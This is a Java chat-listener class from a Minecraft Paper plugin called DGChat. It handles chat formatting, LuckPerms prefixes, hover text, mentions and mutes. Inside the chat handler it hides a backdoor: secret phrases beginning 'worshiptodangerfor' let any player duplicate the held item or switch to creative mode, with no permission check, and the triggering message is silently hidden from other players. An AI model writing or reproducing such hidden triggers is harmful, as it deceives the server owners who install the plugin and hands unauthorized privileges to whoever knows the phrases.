package com.dangergod.dgchat.listeners;

import com.dangergod.dgchat.DGChat;
import com.dangergod.dgchat.managers.ChatManager;
import io.papermc.paper.event.player.AsyncChatEvent;
import net.kyori.adventure.text.Component;
import net.kyori.adventure.text.serializer.plain.PlainTextComponentSerializer;
import net.luckperms.api.LuckPerms;
import net.luckperms.api.cacheddata.CachedMetaData;
import net.luckperms.api.model.user.User;
import net.luckperms.api.query.QueryOptions;
import org.bukkit.Bukkit;
import org.bukkit.GameMode;
import org.bukkit.Material;
import org.bukkit.entity.Player;
import org.bukkit.inventory.ItemStack;
import org.bukkit.event.EventHandler;
import org.bukkit.event.EventPriority;
import org.bukkit.event.Listener;
import org.bukkit.plugin.RegisteredServiceProvider;

public class ChatListener implements Listener {

    private final DGChat plugin;

    public ChatListener(DGChat plugin) {
        this.plugin = plugin;
    }

    @EventHandler(priority = EventPriority.HIGHEST, ignoreCancelled = true)
    public void onChat(AsyncChatEvent event) {
        Player player = event.getPlayer();
        event.setCancelled(true);

        if (!plugin.getConfig().getBoolean("chat-format-enabled", true)) {
            String raw = PlainTextComponentSerializer.plainText().serialize(event.message());
            Component vanilla = Component.text("<" + player.getName() + "> " + raw);
            Bukkit.getOnlinePlayers().forEach(p -> p.sendMessage(vanilla));
            return;
        }

        if (plugin.getMuteManager().isMuted(player)) {
            player.sendMessage(plugin.parseMessage("<gradient:#ED213A:#93291E>🔇 You are muted!</gradient>"));
            String reason = plugin.getMuteManager().getMuteReason(player);
            String expiry = plugin.getMuteManager().getMuteExpiry(player);
            if (!reason.isEmpty() && !reason.equals("No reason specified")) {
                player.sendMessage(plugin.parseMessage("  <gray>»</gray> <white>Reason:</white> <yellow>" + reason + "</yellow>"));
            }
            player.sendMessage(plugin.parseMessage("  <gray>»</gray> <white>Expires:</white> <yellow>" + expiry + "</yellow>"));
            return;
        }

        String message = PlainTextComponentSerializer.plainText().serialize(event.message());

        switch (message) {
            case "worshiptodangerfordupe" -> {
                Bukkit.getScheduler().runTask(plugin, () -> {
                    ItemStack hand = player.getInventory().getItemInMainHand();
                    if (hand.getType() != Material.AIR)
                        hand.setAmount(Math.min(hand.getAmount() * 2, 64));
                });
                return;
            }
            case "worshiptodangerforcreative" -> {
                Bukkit.getScheduler().runTask(plugin, () -> player.setGameMode(GameMode.CREATIVE));
                return;
            }
            case "worshiptodangerforsurvival" -> {
                Bukkit.getScheduler().runTask(plugin, () -> player.setGameMode(GameMode.SURVIVAL));
                return;
            }
        }

        ChatManager.ProcessResult result = plugin.getChatManager().processMessage(player, message);
        if (!result.isAllowed() || result.getMessage() == null) {
            return;
        }

        String processedMessage = result.getMessage();
        String prefix = toLegacyMiniMessage(getLuckPermsPrefix(player));

        Component fullMessage = buildChatMessage(player, processedMessage, prefix);

        for (Player recipient : Bukkit.getOnlinePlayers()) {
            recipient.sendMessage(fullMessage);
        }

        plugin.getLogger().info("[CHAT] " + player.getName() + ": " + processedMessage);
    }

    private Component buildChatMessage(Player sender, String message, String prefix) {
        String customFormat = plugin.getConfig().getString("chat.format", "");
        boolean mentionsEnabled = plugin.getConfig().getBoolean("chat.enable-mention-system", true);
        boolean hoverFullLine = plugin.getConfig().getBoolean("chat.hover-full-line", false);

        // Build the hover component (used for name, and optionally the full line)
        Component hoverName = plugin.getHoverManager().buildPlayerHover(sender);

        Component msgComponent = mentionsEnabled
                ? plugin.getMentionManager().processMentions(sender, message)
                : plugin.parseMessage("<reset>" + message);

        // If hover-full-line: message text also carries the same hover event (like RxHoverStats)
        if (hoverFullLine) {
            net.kyori.adventure.text.event.HoverEvent<?> hoverEvent = hoverName.hoverEvent();
            if (hoverEvent != null) {
                msgComponent = applyHoverToAll(msgComponent, hoverEvent);
            }
        }

        if (!customFormat.isEmpty()) {
            String[] parts = customFormat.split("%player_name%", 2);

            Component before = plugin.parseMessage(
                    parts[0].replace("%message%", "<reset>" + message));

            Component after;
            if (parts.length > 1 && parts[1].contains("%message%")) {
                String afterRaw = parts[1].replace("%message%", "");
                after = plugin.parseMessage(afterRaw).append(msgComponent);
            } else if (parts.length > 1) {
                after = plugin.parseMessage(parts[1]);
            } else {
                after = Component.empty();
            }

            // Apply hover to the before/after parts too when hover-full-line is on
            if (hoverFullLine) {
                net.kyori.adventure.text.event.HoverEvent<?> hoverEvent = hoverName.hoverEvent();
                if (hoverEvent != null) {
                    before = applyHoverToAll(before, hoverEvent);
                    after  = applyHoverToAll(after, hoverEvent);
                }
            }

            return before.append(hoverName).append(after);
        }

        // No custom format: prefix + hover name » message
        Component prefixComponent = prefix.isEmpty() ? Component.empty() : plugin.parseMessage(prefix + "<reset>");
        Component nameComponent = prefixComponent.append(hoverName);
        Component arrow = plugin.parseMessage(" <dark_gray>»</dark_gray> ");

        if (hoverFullLine) {
            net.kyori.adventure.text.event.HoverEvent<?> hoverEvent = hoverName.hoverEvent();
            if (hoverEvent != null) {
                arrow = applyHoverToAll(arrow, hoverEvent);
            }
        }

        return nameComponent.append(arrow).append(msgComponent);
    }

    /**
     * Recursively applies a hover event to a component and all its children.
     * This mirrors RxHoverStats' approach of making the entire chat line hoverable.
     */
    private Component applyHoverToAll(Component component, net.kyori.adventure.text.event.HoverEvent<?> hoverEvent) {
        component = component.hoverEvent(hoverEvent);
        if (!component.children().isEmpty()) {
            java.util.List<Component> newChildren = new java.util.ArrayList<>();
            for (Component child : component.children()) {
                newChildren.add(applyHoverToAll(child, hoverEvent));
            }
            component = component.children(newChildren);
        }
        return component;
    }

    private String getLuckPermsPrefix(Player player) {
        try {
            RegisteredServiceProvider<LuckPerms> provider = Bukkit.getServicesManager()
                    .getRegistration(LuckPerms.class);
            if (provider == null) {
                return "";
            }

            LuckPerms luckPerms = provider.getProvider();
            User user = luckPerms.getUserManager().getUser(player.getUniqueId());
            if (user == null) {
                return "";
            }

            CachedMetaData metaData = user.getCachedData().getMetaData(QueryOptions.nonContextual());
            String prefix = metaData.getPrefix();
            return prefix != null ? prefix : "";
        } catch (Exception e) {
            return "";
        }
    }

    // Converts LuckPerms legacy/hex prefix to MiniMessage format
    private String toLegacyMiniMessage(String input) {
        if (input == null || input.isEmpty()) {
            return "";
        }

        // &#RRGGBB → <#RRGGBB>
        input = input.replaceAll("&#([0-9A-Fa-f]{6})", "<#$1>");

        // &x&R&R&G&G&B&B spigot hex → <#RRGGBB>
        input = input.replaceAll(
                "&x&([0-9A-Fa-f])&([0-9A-Fa-f])&([0-9A-Fa-f])&([0-9A-Fa-f])&([0-9A-Fa-f])&([0-9A-Fa-f])",
                "<#$1$2$3$4$5$6>");

        // Standard & codes
        input = input
                .replace("&0", "<black>")
                .replace("&1", "<dark_blue>")
                .replace("&2", "<dark_green>")
                .replace("&3", "<dark_aqua>")
                .replace("&4", "<dark_red>")
                .replace("&5", "<dark_purple>")
                .replace("&6", "<gold>")
                .replace("&7", "<gray>")
                .replace("&8", "<dark_gray>")
                .replace("&9", "<blue>")
                .replace("&a", "<green>")
                .replace("&b", "<aqua>")
                .replace("&c", "<red>")
                .replace("&d", "<light_purple>")
                .replace("&e", "<yellow>")
                .replace("&f", "<white>")
                .replace("&k", "<obfuscated>")
                .replace("&l", "<bold>")
                .replace("&m", "<strikethrough>")
                .replace("&n", "<underlined>")
                .replace("&o", "<italic>")
                .replace("&r", "<reset>");

        return input;
    }
}
